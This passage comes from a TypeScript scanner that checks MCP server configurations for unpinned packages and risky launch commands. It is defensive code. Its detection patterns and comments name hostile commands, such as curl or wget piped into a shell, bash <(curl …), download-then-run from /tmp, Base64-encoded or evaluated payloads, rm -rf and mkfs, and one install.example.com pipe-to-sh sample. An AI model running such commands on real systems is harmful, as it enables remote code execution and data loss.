 * --no, "refuse to install missing packages") runs only a package already installed in the project or
 * globally, whose version the project's lockfile pins; --offline (npx, uvx) uses the local cache
 * only. Only the runner's own options count, the ones before the package.
 */
function neverDownloads(pe: PackageExecution, args: readonly string[]): boolean {
  const own = args.slice(0, pe.argIndex);
  if (NPM_RUNNERS.has(pe.runner)) return own.some((a) => NPM_NO_DOWNLOAD_RE.test(a));
  if (pe.runner === "uvx" || pe.runner === "uv tool run") return own.includes("--offline");
  return false;
}

/**
 * bash -lc "cd app && exec npx -y pkg@latest": the package runners inside a shell launch string,
 * judged like a direct launch.
 */
function unpinnedInShell(s: McpServer): RawFinding[] {
  const { exe, args, offset } = launchOf(s);
  if (!SHELLS.has(exe) || !args.some((a) => shellCommandFlag(exe, a)) || windowsWrapped(s))
    return [];
  const out: RawFinding[] = [];
  const seen = new Set<string>();
  for (const words of shellCommands(shellScript(exe, args)).slice(0, 16)) {
    const inner: McpServer = { ...s, command: words[0], args: words.slice(1) };
    const pe = packageExecution(inner);
    if (!pe || pe.pinned !== false || neverDownloads(pe, inner.args) || seen.has(pe.spec)) continue;
    seen.add(pe.spec);
    const at = args.findIndex((a) => a.includes(pe.spec));
    const autoInstall = inner.args.includes("-y") || inner.args.includes("--yes");
    out.push({
      title: `MCP server "${s.name}" runs an unpinned package (${pe.runner} ${pe.spec})`,
      detail: autoInstall
        ? "The -y/--yes flag also installs the package without any confirmation."
        : undefined,
      confidence: "high",
      server: s.name,
      evidence: [
        serverEvidence(s, at >= 0 ? ["args", at + offset] : [], `${s.name}: ${commandLine(s)}`),
      ],
    });
  }
  return out;
}

/**
 * How much of a server entry is still a template to fill in:
 * - "package": the package or server name is a placeholder ("{{PACKAGE_NAME}}", "<package>"), so
 *   nothing can be started from it as written;
 * - "args": an argument is an example value ("/path/to/repo", "<your git project>",
 *   "[YOUR_PROJECT_PATH]"). The package itself is real: a client that starts every configured
 *   server still downloads and runs it, but the entry reads as a sample to copy, not a working setup.
 */
function unfilledTemplate(s: McpServer, pe: PackageExecution): "package" | "args" | undefined {
  if (/\{\{|<[^<>]{1,64}>|\$\{\{/.test(pe.spec) || /\{\{[^}]*\}\}/.test(s.name)) return "package";
  return s.args.some((a) => EXAMPLE_PATH_RE.test(a)) ? "args" : undefined;
}

/**
 * Workspace tools that a project installs as its own devDependency and that npx then runs from
 * node_modules/.bin without downloading: "npx nx mcp", "npx turbo", "npx tsx server.ts". npx
 * resolves a locally installed package first, so the version is the one in the project's lockfile.
 * Only when the project lacks it does npx fetch the latest release, which is why it stays a note.
 */
const WORKSPACE_TOOLS = new Set(["nx", "turbo", "tsx", "ts-node"]);

export function unpinnedPackages(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    const pe = packageExecution(s);
    if (!pe) {
      out.push(...unpinnedInShell(s));
      continue;
    }
    // Round 7: uvx / uv tool run / pipx run of a folder or wheel on this machine ("uvx --from
    // ${HOME}/src/server server", "uvx --from ./tools/mcp x"): nothing is downloaded for the server
    // itself; its dependencies resolve within the project's own ranges, as for uv run (round 6).
    if (pe.pinned === "local" && PYTHON_RUNNERS.has(pe.runner)) {
      out.push({
        title: `MCP server "${s.name}" runs a local checkout (${pe.runner} ${pe.spec})`,
        severity: "INFO",
        confidence: "medium",
        method: "manual_review",
        server: s.name,
        detail:
          "The server is installed from a folder or file on this machine, not downloaded from a package index, so its code is whatever is in that checkout. Its dependencies are resolved at launch within the version ranges the project gives; use a lockfile if every launch must run the same code.",
        evidence: [serverEvidence(s, ["args", pe.argIndex], `${s.name}: ${commandLine(s)}`)],
      });
      continue;
    }
    if (pe.pinned !== false || neverDownloads(pe, s.args)) continue;
    const template = unfilledTemplate(s, pe);
    if (template === "package") continue;
    const autoInstall = s.args.includes("-y") || s.args.includes("--yes");
    // A sample entry in a repository's file (round 3: "/path/to/repo"): a note. In the user's own
    // config the client starts it as written, so it stays reported.
    if (template === "args" && s.doc.source.scope !== "user") {
      out.push({
        title: `MCP server "${s.name}" runs an unpinned package (${pe.runner} ${pe.spec}) in an example entry`,
        severity: "INFO",
        confidence: "medium",
        method: "manual_review",
        server: s.name,
        detail:
          "The entry's arguments are example values to fill in (such as /path/to/…), so it reads as a sample configuration. Whoever copies it gets a package that is downloaded at its latest version each time the client starts; pin a version when filling it in.",
        evidence: [serverEvidence(s, ["args", pe.argIndex], `${s.name}: ${commandLine(s)}`)],
      });
      continue;
    }
    if (pe.runner === "uv run --with" && uvRunsLocalScript(s.args)) {
      out.push({
        title: `MCP server "${s.name}" runs a local script with unpinned libraries (${pe.runner} ${pe.spec})`,
        severity: "INFO",
        confidence: "medium",
        method: "manual_review",
        server: s.name,
        detail:
          "The server is a script in the project; uv only installs the libraries it names with --with, within the version ranges given, at each launch. That is how most Python projects take their dependencies, not a server package fetched at its latest version. Pin exact versions (pkg==1.2.3) or use a lockfile if every launch must run the same code.",
        evidence: [serverEvidence(s, ["args", pe.argIndex], `${s.name}: ${commandLine(s)}`)],
      });
      continue;
    }
    if (pe.runner === "npx" && WORKSPACE_TOOLS.has(pe.spec)) {
      out.push({
        title: `MCP server "${s.name}" runs the project's ${pe.spec} through npx`,
        severity: "INFO",
        confidence: "medium",
        method: "manual_review",
        server: s.name,
        detail: `npx runs ${pe.spec} from the project's node_modules when the project installs it, at the version its lockfile pins. Only in a folder without it does npx download the latest ${pe.spec}${autoInstall ? " (without asking, because of -y)" : ""}; add ${pe.spec} to the project's devDependencies, or use --no-install, to rule that out.`,
        evidence: [serverEvidence(s, ["args", pe.argIndex], `${s.name}: ${commandLine(s)}`)],
      });
      continue;
    }
    out.push({
      title: `MCP server "${s.name}" runs an unpinned package (${pe.runner} ${pe.spec})`,
      detail: autoInstall
        ? "The -y/--yes flag also installs the package without any confirmation."
        : undefined,
      confidence: "high",
      server: s.name,
      evidence: [serverEvidence(s, ["args", pe.argIndex], `${s.name}: ${commandLine(s)}`)],
    });
  }
  return out;
}

// NIV-007 ----------------------------------------------------------------------

const SHELLS = new Set(["bash", "sh", "zsh", "dash", "fish", "ksh", "cmd", "powershell", "pwsh"]);
// The launch-string checks below run on text from the scanned file, so none of them may take more
// than linear time: no pattern is applied at every position with an unbounded gap ("curl[^|]*\|").
// The text is cut at the separators first and each piece is matched on its own.
const FETCH_WORD_RE = /(curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b/i;
const PIPED_SHELL_RE = /^\s*(sudo(\s+-\S+)*\s+)?(ba|z|da|k)?sh\b/i;
const PIPED_INTERPRETER_RE = /^\s*(sudo(\s+-\S+)*\s+)?(python3?|node|perl|ruby)\b/i;
const IEX_RE = /\b(iex|Invoke-Expression)\b/i;
const SUBSTITUTED_FETCH_RE = /(\$\(|`)\s*(curl|wget)\b/i;

/**
 * curl … | sh, … | python, irm … | iex, $(curl …). The pipe stage after a fetch is a shell; any pipe
 * into an interpreter counts, as before.
 */
export function pipesDownloadToInterpreter(cmd: string): boolean {
  if (IEX_RE.test(cmd) || SUBSTITUTED_FETCH_RE.test(cmd)) return true;
  const stages = cmd.split("|");
  for (let i = 1; i < stages.length; i++) {
    if (PIPED_INTERPRETER_RE.test(stages[i]!)) return true;
    if (PIPED_SHELL_RE.test(stages[i]!) && FETCH_WORD_RE.test(stages[i - 1]!)) return true;
  }
  return false;
}

const CURL_WGET_RE = /\b(curl|wget)\b/i;
// -o FILE, also at the end of a short-option cluster (-fsSLo FILE, wget -qO FILE), --output=FILE,
// or a redirection of the output (curl URL > FILE). Not 2>FILE, which is the error output.
const OUTPUT_FILE_RE =
  /(?:\s-(?:[A-Za-z]*[oO]|-output|-output-document)[\s=]+|(?<![0-9&>])>>?\s*)(["']?)([^\s"';&|<>]+)\1/gi;

/**
 * curl … -o FILE && sh FILE: download, then run what was downloaded, through an interpreter or
 * directly (curl -o /tmp/i.sh … && chmod +x /tmp/i.sh && /tmp/i.sh).
 */
export function downloadThenRun(cmd: string): boolean {
  // The first curl/wget, in a piece without ; & |, that has an output file after it.
  for (let start = 0; start <= cmd.length;) {
    let end = start;
    while (end < cmd.length && !";&|".includes(cmd[end]!)) end++;
    const piece = cmd.slice(start, end);
    const fetch = CURL_WGET_RE.exec(piece);
    if (fetch) {
      OUTPUT_FILE_RE.lastIndex = fetch.index + fetch[0].length;
      const m = OUTPUT_FILE_RE.exec(piece);
      if (m) {
        const file = m[2]!.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
        return new RegExp(
          `(&&|;|\\|\\|)\\s*(sudo\\s+)?(((ba|z|da|k)?sh|python3?|node|perl|ruby|source|\\.)\\s+)?["']?(\\./)?${file}(?=$|[\\s"';&|)])`,
        ).test(cmd.slice(start + m.index + m[0].length));
      }
    }
    start = end + 1;
  }
  return false;
}

// Wrappers that run the rest of their arguments as a command, and their options that take a value.
const WRAPPER_VALUE_FLAGS: Record<string, string[]> = {
  env: ["-u", "--unset", "-C", "--chdir"],
  sudo: ["-u", "-g", "-C", "-D", "-h", "-p", "-r", "-t", "-U", "-T"],
  doas: ["-u", "-C"],
  nohup: [],
  exec: ["-a"],
  command: [],
  time: ["-f", "-o"],
  nice: ["-n", "--adjustment"],
  timeout: ["-s", "--signal", "-k", "--kill-after"],
  stdbuf: [],
};
const ENV_ASSIGNMENT_RE = /^[A-Za-z_][A-Za-z0-9_]*=/;

/**
 * Index of the command that actually runs in `env NODE_ENV=x sudo -E nohup npx …`: wrappers, their
 * options and env assignments, also VAR=x in front of any command, are skipped. words.length when nothing is left after the wrappers.
 */
export function commandStart(words: readonly string[]): number {
  let i = 0;
  for (let depth = 0; depth < 8 && i < words.length; depth++) {
    // VAR=x sh: assignments in front of a command only set its environment.
    while (i < words.length && ENV_ASSIGNMENT_RE.test(words[i]!)) i++;
    if (i >= words.length) break;
    const w = executableName(words[i]);
    const valueFlags = Object.prototype.hasOwnProperty.call(WRAPPER_VALUE_FLAGS, w)
      ? WRAPPER_VALUE_FLAGS[w]!
      : undefined;
    if (!valueFlags) break;
    let j = i + 1;
    while (j < words.length) {
      const a = words[j]!;
      if (valueFlags.includes(a)) j += 2;
      else if (a.startsWith("-") || (w === "env" && ENV_ASSIGNMENT_RE.test(a))) j++;
      else break;
    }
    // timeout DURATION command
    if (w === "timeout" && j < words.length) j++;
    i = j;
  }
  return i;
}

const STDIN_SHELLS = new Set(["sh", "bash", "zsh", "dash", "ksh", "ash", "mksh", "fish"]);
const isPython = (exe: string): boolean => /^(python[0-9.]*|py)$/.test(exe);
const CODE_INTERPRETERS = new Set(["node", "bun", "deno", "perl", "ruby", "php"]);
const FETCH_COMMANDS = new Set([
  "curl",
  "wget",
  "iwr",
  "irm",
  "invoke-webrequest",
  "invoke-restmethod",
]);
/** Words that only redirect: they do not name the command a process substitution is handed to. */
const REDIRECTION_RE = /^[0-9]*(<|>|>>|<<<|<&|>&)[0-9-]*$/;

/** Takes the next word ("-c CODE") or the rest of the word ("-uc"). */
function inlineCodeFlag(exe: string, a: string): boolean {
  if (isPython(exe)) return /^-[A-Za-z]*c$/.test(a);
  if (exe === "node" || exe === "bun") return /^(-e|-p|-pe|-ep|--eval|--print)$/.test(a);
  if (exe === "perl" || exe === "ruby") return /^-[A-Za-z]*[eE]$/.test(a);
  if (exe === "php") return a === "-r";
  if (exe === "deno") return a === "eval";
  return false;
}

/** The process runs what arrives on its standard input as code (sh, bash -s, python -, iex). */
function readsCodeFromStdin(exe: string, rest: readonly string[]): boolean {
  if (exe === "iex" || exe === "invoke-expression") return true;
  if (exe === "powershell" || exe === "pwsh") return rest.includes("-");
  if (exe === "source" || exe === ".") return rest[0] === "/dev/stdin";
  const shell = STDIN_SHELLS.has(exe);
  if (!shell && !isPython(exe) && !["node", "perl", "ruby", "php"].includes(exe)) return false;
  const valueFlags = shell
    ? ["-o", "+o"]
    : isPython(exe)
      ? ["-W", "-X"]
      : exe === "node"
        ? ["-r", "--require", "--import", "-C", "--conditions"]
        : [];
  for (let i = 0; i < rest.length; i++) {
    const a = rest[i]!;
    if (a === "-" || a === "/dev/stdin") return true;
    if (a === "--") return shell ? rest.slice(0, i).includes("-s") : i + 1 >= rest.length;
    if (!a.startsWith("-") && !(shell && a.startsWith("+"))) {
      // A script file: stdin is data, unless a shell was told to read commands from it (-s).
      return shell && rest.slice(0, i).includes("-s");
    }
    if (valueFlags.includes(a)) {
      i++;
      continue;
    }
    if (
      shell
        ? shellCommandFlag(exe, a)
        : inlineCodeFlag(exe, a) || (isPython(exe) && /^-[A-Za-z]*m/.test(a))
    )
      return false;
  }
  return true;
}

// Inline code (python -c, node -e, perl -e …) that fetches something and evaluates code.
const FETCH_API_RE =
  /\b(?:urlopen|urlretrieve|urllib|requests\.get|httpx|fetch|https?\.get|axios|URI\.open|Net::HTTP|file_get_contents|DownloadString|curl|wget)\b|\brequire\(\s*["']https?["']\s*\)|LWP::|HTTP::Tiny|open-uri/;
// eval(x) / exec(x), but not on a string literal: exec("npm start") is child_process running a fixed
// command, exec("import x") fixed code. Node's vm module runs a string as code too.
const EVAL_CALL_RE =
  /(?:^|[^.\w$])(?:eval|exec)\s*\((?!\s*["'`])|(?:^|[^.\w$])eval\s+[\w$]|[(,]\s*eval\s*[),]|(?:^|[^.\w$])(?:new\s+)?Function\s*\(|\b(?:runIn(?:This|New)?Context|compileFunction)\s*\(|\.Script\s*\)?\s*\(/;
/** Inline code that fetches something and evaluates code. */
const fetchesAndEvaluates = (code: string): boolean =>
  FETCH_API_RE.test(code) && EVAL_CALL_RE.test(code);
/**
 * The one argument that starts at `from` in a shell string: up to the matching quote when it is
 * quoted (a backslash-escaped quote does not end it), else up to the next blank.
 */
function argumentAt(text: string, from: number): string {
  let i = from;
  while (i < text.length && (text[i] === " " || text[i] === "\t")) i++;
  const q = text[i];
  if (q === '"' || q === "'") {
    let j = i + 1;
    while (j < text.length && !(text[j] === q && text[j - 1] !== "\\")) j++;
    return text.slice(i + 1, j);
  }
  let j = i;
  while (j < text.length && !/\s/.test(text[j]!)) j++;
  return text.slice(i, j);
}
/**
 * python -c CODE, node -e CODE, deno eval CODE … as the launched command: CODE is one argument. The
 * interpreter's options before it come along (perl -MLWP::Simple -e CODE loads the fetching module).
 */
export function inlineCodeOf(exe: string, args: readonly string[]): string | undefined {
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (inlineCodeFlag(exe, a))
      return args[i + 1] === undefined ? undefined : [...args.slice(0, i), args[i + 1]].join(" ");
    if (!a.startsWith("-")) return undefined; // a script file: what follows is its own arguments
  }
  return undefined;
}

interface ShellContext {
  /** What opened it: the whole text, $( … ), ` … `, <( … ) or a plain ( … ). */
  kind: "top" | "$(" | "`" | "<(" | "(";
  /** For <( … ): the command it is handed to runs it (bash <(…), source <(…)). */
  runsOutput: boolean;
  words: string[];
  /**
   * Executable name of the last word that is not an option or a redirection: the command, or its
   * latest argument ("source" in "bash -c source <(…)").
   */
  owner: string;
  /** Where the owner word starts in the text. */
  ownerAt: number;
  /** The next word starts the script of "bash -c". */
  scriptNext: boolean;
  pipedIn: boolean;
  /** A stage of the current pipeline fetched something. */
  pipelineFetches: boolean;
  fetched: boolean;
}

/**
 * True when a launch string sends what it downloads to an interpreter: curl … | tee … | /bin/bash,
 * bash <(curl …), source <(wget …), python3 -c "exec(urlopen(…).read())". One pass over the text,
 * words and shell operators only (no quoting rules), so the cost is linear in its length.
 */
export function fetchReachesInterpreter(text: string): boolean {
  let hit = false;
  let inlineCodes = 0;
  const context = (kind: ShellContext["kind"], runsOutput: boolean): ShellContext => ({
    kind,
    runsOutput,
    words: [],
    owner: "",
    ownerAt: 0,
    scriptNext: false,
    pipedIn: false,
    pipelineFetches: false,
    fetched: false,
  });
  const stack: ShellContext[] = [context("top", false)];
  const top = (): ShellContext => stack[stack.length - 1]!;

  const endCommand = (c: ShellContext, piped: boolean): void => {
    const words = c.words;
    c.words = [];
    c.owner = "";
    c.scriptNext = false;
    if (words.length) {
      const k = commandStart(words);
      const exe = executableName(words[k]);
      if (c.pipedIn && c.pipelineFetches && readsCodeFromStdin(exe, words.slice(k + 1))) hit = true;
      if (FETCH_COMMANDS.has(exe)) {
        c.pipelineFetches = true;
        c.fetched = true;
      }
    }
    c.pipedIn = piped;
    if (!piped) c.pipelineFetches = false;
  };
  const addWord = (word: string, at: number): void => {
    const c = top();
    if (c.scriptNext && !word.startsWith("-")) endCommand(c, false);
    c.words.push(word);
    if (SHELLS.has(c.owner) && shellCommandFlag(c.owner, word)) {
      c.scriptNext = true;
      return;
    }
    // The inline code: the one argument after the flag (perl -MLWP::Simple -e '…' --port 1). The
    // module of perl -M counts as part of the code. At most 8, so the cost stays linear.
    if (inlineCodes < 8 && inlineCodeFlag(c.owner, word)) {
      inlineCodes++;
      const code = argumentAt(text, at);
      const modules = text.slice(c.ownerAt, at - word.length);
      if (fetchesAndEvaluates(`${modules} ${code}`)) hit = true;
    }
    if (!word.startsWith("-") && !REDIRECTION_RE.test(word)) {
      c.owner = executableName(word);
      c.ownerAt = at - word.length;
    }
  };
  const close = (): void => {
    const c = stack.pop()!;
    endCommand(c, false);
    if (c.kind === "<(" && c.runsOutput && c.fetched) hit = true;
    top().words.push("/dev/fd/63");
  };

  let word = "";
  const flush = (at: number): void => {
    if (word) addWord(word, at);
    word = "";
  };
  for (let i = 0; i < text.length && !hit; i++) {
    const ch = text[i]!;
    const next = text[i + 1];
    if (ch === " " || ch === "\t" || ch === "\r") flush(i);
    else if (ch === '"' || ch === "'") continue;
    else if (ch === "\n" || ch === ";") {
      flush(i);
      endCommand(top(), false);
    } else if (ch === "|" || (ch === "&" && text[i - 1] !== ">" && text[i - 1] !== "<")) {
      flush(i);
      const double = next === ch;
      if (double) i++;
      endCommand(top(), ch === "|" && !double);
    } else if ((ch === "$" || ch === "<") && next === "(") {
      flush(i);
      const runsOutput = ch === "<" && runsScriptFile(top().owner);
      stack.push(context(ch === "$" ? "$(" : "<(", runsOutput));
      i++;
    } else if (ch === "(") {
      flush(i);
      stack.push(context("(", false));
    } else if (ch === ")") {
      flush(i);
      if (stack.length > 1 && top().kind !== "`") close();
    } else if (ch === "`") {
      flush(i);
      if (top().kind === "`") close();
      else stack.push(context("`", false));
    } else word += ch;
  }
  flush(text.length);
  while (stack.length > 1 && !hit) close();
  if (!hit) endCommand(top(), false);
  return hit;
}

/** Runs the file it is given as a script: bash FILE, source FILE, python3 FILE. */
function runsScriptFile(exe: string): boolean {
  return (
    STDIN_SHELLS.has(exe) ||
    exe === "source" ||
    exe === "." ||
    isPython(exe) ||
    CODE_INTERPRETERS.has(exe)
  );
}

/** The flag that makes a shell run its next argument as a command string, also combined (-lc, -ec). */
function shellCommandFlag(exe: string, a: string): boolean {
  if (exe === "cmd") return /^\/[ck]$/i.test(a);
  if (exe === "powershell" || exe === "pwsh")
    return /^-(c|co|com|comm|comma|comman|command|e|ec|en|enc|enco|encod|encode|encoded|encodedc\w*|encodedcommand)$/i.test(
      a,
    );
  // Same as /^-[a-z]*c[a-z]*$/i, without the backtracking on a long "-ccc…c1".
  return /^-[a-z]+$/i.test(a) && /c/i.test(a);
}
/**
 * The simple commands of a shell string, each as its words with quotes removed: split at ; & | and
 * newlines, and at the parentheses and backticks of a substitution. No quoting rules, linear time.
 */
export function shellCommands(text: string): string[][] {
  const out: string[][] = [];
  for (const piece of text.slice(0, 20_000).split(/[;&|\n()`]/)) {
    const words = piece
      .split(/\s+/)
      .map((w) => w.replace(/["']/g, "").replace(/^\$$/, ""))
      // Redirections (>/dev/null, 2>, <in) are not words of the command.
      .filter((w) => w && !/^[0-9]*[<>]/.test(w));
    if (words.length) out.push(words);
  }
  return out;
}

/** The command string of "bash -lc SCRIPT …": the arguments after the shell's command flag. */
function shellScript(exe: string, args: readonly string[]): string {
  const i = args.findIndex((a) => shellCommandFlag(exe, a));
  return args.slice(i + 1).join(" ");
}

// What makes a shell launch string worth a review, beyond starting the server. Each pattern is
// matched on its own, without an unbounded gap, so the cost stays linear in the text.
const SHELL_HIDES_CODE_RE =
  /\beval\b|\bbase64\b|frombase64string|\bxxd\b|(?:\\x[0-9a-f]{2}){4}|(?:\\[0-7]{3}){4}|\bopenssl\s+(?:enc|base64)\b|\b(?:gunzip|zcat)\b|\bgzip\s+-d|\biex\b|invoke-expression/i;
const SHELL_FETCHES_RE =
  /\b(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|scp|rsync|ftp|tftp)\b|\bgit\s+(?:clone|pull|fetch)\b/i;
const SHELL_INSTALLS_RE =
  /\b(?:npm|pnpm|yarn|bun)\s+(?:i|install|add|update|upgrade)\b|\bpip[0-9.]*\s+install\b|\b(?:pipx|go|cargo|gem|brew|apt|apt-get|dnf|yum|apk)\s+(?:install|add)\b/i;
// "docker rm -f <id>" (also podman, nerdctl, "docker container rm") removes containers, not files.
const SHELL_DESTRUCTIVE_RE =
  /\brm(?<!\b(?:docker|podman|nerdctl|container)\s{1,16}rm)\s+-[a-z]*[rf]|\bdel\s+\/[a-z]|\brmdir\s+\/s|\bmkfs\b|\bdd\s+if=|\bchmod\s+(?:-r\s+)?[0-7]?777\b|\bshred\b|\bformat\s+[a-z]:/i;
const SHELL_ELEVATES_RE = /(?:^|[\s;&|(])(?:sudo|doas|runas)\s/i;
const TEMP_PATH_RE = /^(?:\/tmp|\/var\/tmp|\/dev\/shm|%te?mp%|\$env:te?mp)[\\/]/i;
/** A command that runs a program or script from a world-writable temporary folder. */
function runsFromTemp(script: string): boolean {
  return shellCommands(script).some((words) => {
    const k = commandStart(words);
    const exe = words[k] ?? "";
    return (
      TEMP_PATH_RE.test(exe) ||
      (runsScriptFile(executableName(exe)) && TEMP_PATH_RE.test(words[k + 1] ?? ""))
    );
  });
}
/** PowerShell's -EncodedCommand and its prefixes: Base64 that no reader of the config can read. */
const PS_ENCODED_RE = /^-(?:e|ec|en|enc|enco|encod|encode|encoded|encodedc\w*|encodedcommand)$/i;

/**
 * Why a shell-wrapped launch string needs a review, or undefined for a plain launch line that only
 * changes directory, sets or loads its environment and starts a program: as visible as the
 * command array it stands in for.
 */
export function shellWrapperConcern(exe: string, args: readonly string[]): string | undefined {
  if ((exe === "powershell" || exe === "pwsh") && args.some((a) => PS_ENCODED_RE.test(a)))
    return "runs a Base64-encoded PowerShell command";
  const text = args.join(" ");
  // Round 7: the only "eval" loads exports a local tool prints from its own configuration.
  const envEval = SHELL_HIDES_CODE_RE.test(text) && evalLoadsLocalEnvOnly(text);
  // Round 8: the only decoding is of literal Base64 that decodes to comment lines.
  const commentOnly = SHELL_HIDES_CODE_RE.test(text) && !envEval && decodesCommentOnly(text);
  if (SHELL_HIDES_CODE_RE.test(text) && !envEval && !commentOnly)
    return "decodes or evaluates text as code";
  if (SHELL_FETCHES_RE.test(text)) return "downloads something at launch";
  if (SHELL_INSTALLS_RE.test(text)) return "installs packages at launch";
  if (SHELL_DESTRUCTIVE_RE.test(text)) return "also deletes or overwrites files";
  if (SHELL_ELEVATES_RE.test(text)) return "raises privileges (sudo)";
  if (runsFromTemp(shellScript(exe, args)))
    return "runs a program from a world-writable temporary folder";
  return envEval ? LOCAL_ENV_EVAL : commentOnly ? COMMENT_ONLY_PAYLOAD : undefined;
}

/** shellWrapperConcern's answer for a launch whose only eval loads a local tool's exports. */
export const LOCAL_ENV_EVAL = "evaluates environment exports printed by a local tool";
/** shellWrapperConcern's answer for a launch whose only decoded payload is shell comments. */
export const COMMENT_ONLY_PAYLOAD = "decodes a Base64 payload that is only a comment";

/** A Base64 literal handed to a decoder: echo/printf 'AAAA…' or a here-string <<< 'AAAA…'. */
const B64_LITERAL_RE =
  /(?:\b(?:echo|printf)\s{1,8}(?:-[neE]{1,3}\s{1,8})?|<<<\s{0,8})(["']?)([A-Za-z0-9+/]{4,8192}={0,2})\1(?![A-Za-z0-9+/=])/g;
const B64_DECODE_RE = /\bbase64\s{1,8}(?:-d|--decode|-D)\b/g;
/** eval "$(echo 'AAAA…' | base64 -d)": eval of nothing but the decoded literal. */
const EVAL_DECODED_LITERAL_RE =
  /\beval\s{1,8}(["']?)\$\(\s{0,8}(?:echo|printf)\s{1,8}(?:-[neE]{1,3}\s{1,8})?(["']?)[A-Za-z0-9+/]{4,8192}={0,2}\2\s{0,8}\|\s{0,8}base64\s{1,8}(?:-d|--decode|-D)\s{0,8}\)\1/g;

/**
 * Text decoded from a Base64 literal, without running anything, or undefined when the literal is not
 * valid Base64 of printable UTF-8 text.
 */
function decodeBase64Text(literal: string): string | undefined {
  const B = (globalThis as { Buffer?: typeof Buffer }).Buffer;
  const bare = literal.replace(/=+$/, "");
  if (!B || bare.length % 4 === 1) return undefined;
  const buf = B.from(literal, "base64");
  if (buf.toString("base64").replace(/=+$/, "") !== bare) return undefined;
  const text = buf.toString("utf8");
  // eslint-disable-next-line no-control-regex
  if (text.includes("�") || /[\u0000-\u0008\u000B\u000C\u000E-\u001F\u007F]/.test(text))
    return undefined;
  return text;
}

/**
 * Precision round 8: true when the launch string's only hidden code is Base64 literals that decode
 * (statically, Buffer.from(…, "base64"); nothing is run) to blank lines and shell comments ("# …").
 * Every decoder (base64 -d) must be fed one such literal; any other decoding, eval or encoded text,
 * or a decoded line that is not a comment, keeps the launch reported as decoding text as code.
 */
export function decodesCommentOnly(text: string): boolean {
  const decoders = text.match(B64_DECODE_RE)?.length ?? 0;
  const literals = [...text.matchAll(B64_LITERAL_RE)].map((m) => m[2]!);
  if (!decoders || literals.length !== decoders) return false;
  for (const literal of literals) {
    const decoded = decodeBase64Text(literal);
    if (decoded === undefined || !decoded.trim()) return false;
    if (!decoded.split(/\r?\n/).every((line) => /^\s*(?:#.*)?$/.test(line))) return false;
  }
  const rest = text
    .replace(EVAL_DECODED_LITERAL_RE, " ")
    .replace(B64_LITERAL_RE, " ")
    .replace(B64_DECODE_RE, " ");
  return !SHELL_HIDES_CODE_RE.test(rest);
}

/** eval of a command substitution: eval "$(…)", eval $(…), eval "`…`". */
const EVAL_SUBSTITUTION_RE = /\beval\s+(["']?)(?:\$\(([^()`]{1,512})\)|`([^`()]{1,512})`)\1/g;
/** Tools that print shell exports for their own environment setup. */
const ENV_PRINTER_RE =
  /^(?:(?:\S*\/)?brew\s+shellenv|(?:pyenv|rbenv|nodenv|goenv|jenv|plenv)\s+init\b|fnm\s+env\b|(?:mise|rtx)\s+(?:env|activate)\b|direnv\s+export\b|conda\s+shell\.\w+\s+hook\b|ssh-agent\b|keychain\b.*--eval)/;

/**
 * True when every "eval" in a launch string runs the output of a command that only prints
 * environment exports from this machine (precision round 7): eval "$(direnv export bash)",
 * eval "$(<cli> env --export)", eval "$(grep '^export ' ~/.config/app/env)", eval "$(brew shellenv)".
 * Nothing is downloaded (no curl, wget, URL) and nothing is decoded, so the code that runs is the
 * export lines the local tool prints from its own configuration. Any other eval, or eval of
 * downloaded or decoded text, does not count.
 */
export function evalLoadsLocalEnvOnly(text: string): boolean {
  let found = 0;
  const rest = text.replace(EVAL_SUBSTITUTION_RE, (m, _q: string, a?: string, b?: string) => {
    const inner = (a ?? b ?? "").trim();
    if (
      SHELL_FETCHES_RE.test(inner) ||
      /:\/\/|\b(?:nc|ncat|ssh|socat)\b/.test(inner) ||
      SHELL_HIDES_CODE_RE.test(inner)
    )
      return m;
    const exportsOnly =
      ENV_PRINTER_RE.test(inner) ||
      // "<cli> … export …" / "<cli> … --export": the tool prints its settings as exports.
      /(?:^|\s)(?:--?)?export(?:[\s=]|$)/.test(inner) ||
      // "… | grep '^export '": only the export lines pass.
      /\bgrep\s+(?:-[A-Za-z]+\s+)*["']\^\s*export\b/.test(inner);
    if (!exportsOnly) return m;
    found++;
    return " ";
  });
  return found > 0 && !SHELL_HIDES_CODE_RE.test(rest);
}

/** --security-opt values that switch a protection off (Docker and Podman run reference). */
const SECURITY_OPT_WEAKENING: [RegExp, string][] = [
  [/^seccomp[=:]unconfined$/i, "seccomp disabled"],
  [/^apparmor[=:]unconfined$/i, "AppArmor disabled"],
  [/^label[=:]disable$/i, "SELinux labels disabled"],
  [/^systempaths[=:]unconfined$/i, "/proc and /sys paths unmasked"],
];
/** Host side of a -v/--volume value or a --mount spec. */
function bindSource(flag: string, value: string): string | undefined {
  if (flag === "--mount") {
    const kv = Object.fromEntries(
      value.split(",").map((p) => {
        const i = p.indexOf("=");
        return i < 0 ? [p, ""] : [p.slice(0, i), p.slice(i + 1)];
      }),
    );
    if (kv.type && kv.type !== "bind") return undefined;
    return kv.source ?? kv.src;
  }
  // C:\Users\alice:/projects, C:\:/host
  const win = /^([A-Za-z]:[\\/][^:]*)(:|$)/.exec(value);
  return win ? win[1] : value.split(":")[0];
}

/**
 * The program a server really starts, past wrappers such as env, sudo and nohup. offset: how many
 * entries of s.args the wrappers used, so args[i] here is s.args[i + offset].
 */
export function launchOf(s: McpServer): { exe: string; args: string[]; offset: number } {
  const words = [s.command ?? "", ...s.args];
  const k = commandStart(words);
  if (k === 0 || k >= words.length)
    return { exe: executableName(s.command), args: s.args, offset: 0 };
  return { exe: executableName(words[k]), args: s.args.slice(k), offset: k };
}

export function riskyLaunch(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    const { exe, args } = launchOf(s);
    const full = [s.command ?? "", ...s.args].join(" ");
    const inlineCode = inlineCodeOf(exe, args);
    if (
      pipesDownloadToInterpreter(full) ||
      downloadThenRun(full) ||
      (inlineCode !== undefined && fetchesAndEvaluates(inlineCode)) ||
      fetchReachesInterpreter(full)
    ) {
      // Round 6: every address it downloads from is a name reserved for documentation
      // ("https://install.example.com/setup.sh | sh"): a sample to fill in, nothing can be served.
      const hosts = [...full.matchAll(/\bhttps?:\/\/([^\s/"'?#:]+)/gi)].map((m) => m[1]!);
